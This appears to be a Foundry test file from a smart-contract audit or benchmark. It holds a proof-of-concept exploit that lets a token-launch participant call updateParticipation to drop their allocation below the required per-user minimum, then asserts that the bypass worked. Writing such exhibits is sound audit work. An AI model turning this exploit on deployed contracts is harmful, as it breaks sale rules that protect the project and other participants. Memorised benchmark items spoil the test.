// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_259_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        LaunchGroupSettings memory settings = _setupLaunchGroup();

        // Configure a non-1:1 token price: 0.5 currency per token.
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true})
        );

        // Victim participates with 1000 tokens, paying 500 currency.
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(
            address(launch),
            _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount)
        );
        launch.participate(req, sig);
        vm.stopPrank();

        // Victim signs an update lowering allocation to 400 tokens, below min 500.
        bytes32 newId = bytes32("newPart");
        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 400 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory updSig = _signRequest(abi.encode(upd));

        bytes memory data = abi.encodeWithSelector(
            Launch.updateParticipation.selector,
            upd,
            updSig
        );

        vm.prank(user1);
        bool ok = _bypass(
            "updateParticipation below minTokenAmountPerUser",
            address(launch),
            data
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(newId);
        assertLt(
            info.tokenAmount,
            settings.minTokenAmountPerUser,
            "token amount not below min"
        );
    }
}
